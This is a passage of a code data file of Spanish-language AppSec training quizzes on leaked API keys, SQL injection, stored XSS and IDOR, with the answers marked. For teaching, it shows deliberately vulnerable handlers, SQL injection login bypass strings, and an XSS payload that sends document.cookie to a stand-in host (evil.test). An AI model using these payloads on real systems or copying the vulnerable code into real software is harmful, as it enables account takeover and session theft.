          id: 'b2',
          label: 'Hacer el repositorio privado sin rotar la llave',
          isCorrect: false,
          explanation: 'El atacante ya copió la llave; seguirá cobrando hasta que la revoques.',
        },
        {
          id: 'b3',
          label: 'Renombrar la variable de `API_KEY` a `MY_SECRET` en el código',
          isCorrect: false,
          explanation: 'El valor de la llave sigue expuesto en texto plano.',
        },
      ],
    },
  },

  'm44-l3-inyeccion-sql': {
    lessonId: 'm44-l3-inyeccion-sql',
    moduleCode: '4.4',
    badge: 'OWASP AppSec · Inyección SQL',
    scenarioTitle: 'Un atacante inició sesión como administrador enviando `\' OR \'1\'=\'1` en el email',
    scenarioContext:
      'El endpoint de login concatena directamente la entrada del usuario dentro de la cadena SQL.',
    artifactLabel: 'Código vulnerable en backend',
    artifactCode: `const sql = "SELECT * FROM users WHERE email = '" + req.body.email + "' AND pass = '" + req.body.pass + "'";
const user = await db.query(sql);`,
    stepA: {
      prompt: 'Paso A · ¿Por qué la entrada `admin@app.com\' --` logra saltarse la verificación de contraseña?',
      options: [
        {
          id: 'a1',
          label: 'Concatenar strings permite que el atacante cierre la comilla y comente (`--`) el resto de la consulta, alterando el código SQL ejecutado',
          isCorrect: true,
          explanation: 'Exacto: la base de datos no distingue entre tu consulta y los datos del usuario cuando los mezclas en un mismo string.',
        },
        {
          id: 'a2',
          label: 'El motor SQL tiene un bug y no soporta `AND`',
          isCorrect: false,
          explanation: 'SQL funciona según lo esperado; la vulnerabilidad está en concatenar entrada no confiable.',
        },
        {
          id: 'a3',
          label: 'Faltó usar `https://` en el formulario',
          isCorrect: false,
          explanation: 'HTTPS cifra el transporte, pero no impide que un payload malicioso llegue al SQL concatenado.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cuál es la defensa definitiva contra Inyección SQL?',
      options: [
        {
          id: 'b1',
          label: 'Usar consultas parametrizadas / prepared statements (`WHERE email = $1`) y verificar contraseñas hasheadas con bcrypt/Argon2',
          isCorrect: true,
          explanation: 'Correcto: los parámetros se envían separados del plan SQL y nunca se interpretan como comandos.',
        },
        {
          id: 'b2',
          label: 'Quitar la palabra `OR` con `.replace("OR", "")` únicamente',
          isCorrect: false,
          explanation: 'Las listas negras con `.replace()` son triviales de evadir (`or`, `OORr`, `UNION`, etc.).',
        },
        {
          id: 'b3',
          label: 'Validar el campo únicamente con `maxlength="30"` en HTML',
          isCorrect: false,
          explanation: 'Un atacante llama directo a la API con `curl` saltándose el HTML, y `\' OR 1=1--` mide solo 10 caracteres.',
        },
      ],
    },
  },

  'm44-l4-xss-validacion': {
    lessonId: 'm44-l4-xss-validacion',
    moduleCode: '4.4',
    badge: 'OWASP AppSec · Cross-Site Scripting (XSS)',
    scenarioTitle: 'Un comentario con `<img src=x onerror=fetch(...)>` ejecuta JavaScript en el navegador de otros usuarios',
    scenarioContext:
      'La sección de reseñas guarda el texto del usuario y lo inserta directamente en el DOM usando `innerHTML` sin escapar ni sanitizar.',
    artifactLabel: 'Código vulnerable en frontend',
    artifactCode: `commentBox.innerHTML = review.text;
// review.text = "<img src=x onerror=fetch('https://evil.test/?c='+document.cookie)>"`,
    stepA: {
      prompt: 'Paso A · ¿Por qué el navegador ejecutó el código malicioso del atacante?',
      options: [
        {
          id: 'a1',
          label: '`innerHTML` interpreta la cadena como HTML/JS ejecutable en lugar de texto plano (XSS almacenado)',
          isCorrect: true,
          explanation: 'Exacto: cualquier usuario que abra la página ejecuta el script del atacante dentro de su propia sesión.',
        },
        {
          id: 'a2',
          label: 'La etiqueta `<img>` no existe en HTML5',
          isCorrect: false,
          explanation: 'Precisamente porque existe y falla al cargar `src=x`, dispara el evento `onerror`.',
        },
        {
          id: 'a3',
          label: 'Faltó un índice en la tabla de comentarios',
          isCorrect: false,
          explanation: 'XSS ocurre al renderizar datos no escapados en el navegador.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Qué combinación bloquea este ataque de raíz?',
      options: [
        {
          id: 'b1',
          label: 'Renderizar como texto seguro (`textContent` / escape por defecto de React), usar cookies `HttpOnly` para sesiones y activar Content-Security-Policy (CSP)',
          isCorrect: true,
          explanation: 'Correcto: defensa en profundidad — evita la ejecución del script y protege las cookies de sesión contra `document.cookie`.',
        },
        {
          id: 'b2',
          label: 'Bloquear únicamente la palabra `<script>` en el frontend',
          isCorrect: false,
          explanation: 'Como muestra el caso, `<img onerror=...>` o `<svg onload=...>` ejecutan JS sin usar `<script>`.',
        },
        {
          id: 'b3',
          label: 'Guardar el comentario en mayúsculas',
          isCorrect: false,
          explanation: 'HTML no distingue mayúsculas en etiquetas ni atributos (`<IMG ONERROR=...>` sigue ejecutándose).',
        },
      ],
    },
  },

  'm44-l5-minimo-privilegio': {
    lessonId: 'm44-l5-minimo-privilegio',
    moduleCode: '4.4',
    badge: 'AppSec · Autorización y Mínimo Privilegio',
    scenarioTitle: 'Cualquier usuario autenticado puede ver facturas ajenas cambiando `/facturas/104` a `/facturas/105`',
    scenarioContext:
      'El endpoint `/api/facturas/:id` verifica que el usuario tenga un JWT válido, pero nunca comprueba si la factura solicitada pertenece al usuario dueño del token.',
    artifactLabel: 'Handler vulnerable (IDOR)',
    artifactCode: `app.get('/api/facturas/:id', requireAuth, async (req, res) => {
  const factura = await db.facturas.findById(req.params.id);
  res.json(factura);
});`,
    stepA: {
      prompt: 'Paso A · ¿Qué vulnerabilidad crítica de autorización (OWASP #1) existe aquí?',
      options: [
        {
          id: 'a1',
          label: 'Control de acceso roto / IDOR: se valida autenticación (quién eres), pero no autorización sobre el recurso (si esa factura es tuya)',
          isCorrect: true,
          explanation: 'Exacto: tener sesión iniciada no te da derecho a leer registros de otros clientes.',
        },
        {
          id: 'a2',
          label: 'Faltó comprimir el JSON con gzip',
          isCorrect: false,
          explanation: 'La compresión no controla permisos de acceso.',
        },
        {
          id: 'a3',
          label: 'El endpoint debería ser `POST` en lugar de `GET`',
          isCorrect: false,
          explanation: 'Cambiar el verbo HTTP no impide que un atacante envíe otro `id` en el body.',
        },
      ],
    },
    stepB: {
      prompt: 'Paso B · ¿Cómo corriges el endpoint siguiendo mínimo privilegio?',
      options: [
        {
          id: 'b1',
          label: 'Filtrar la consulta por dueño (`WHERE id = $1 AND user_id = $2` usando `req.user.id` del JWT) y devolver `404`/`403` si no coincide',
          isCorrect: true,
          explanation: 'Correcto: ligas siempre el acceso al identificador del usuario autenticado en el servidor.',
        },
        {
          id: 'b2',
          label: 'Ocultar el enlace a otras facturas en el menú del frontend',
          isCorrect: false,
          explanation: 'Cualquiera puede cambiar el número en la URL o usar `curl`.',
        },
        {
          id: 'b3',
          label: 'Recibir `user_id` en un query param `?user_id=1` enviado por el cliente',
          isCorrect: false,
          explanation: 'El atacante también puede cambiar `?user_id=2`; la identidad debe salir siempre de la sesión/JWT verificado en el servidor.',
        },
      ],
    },
  },
};
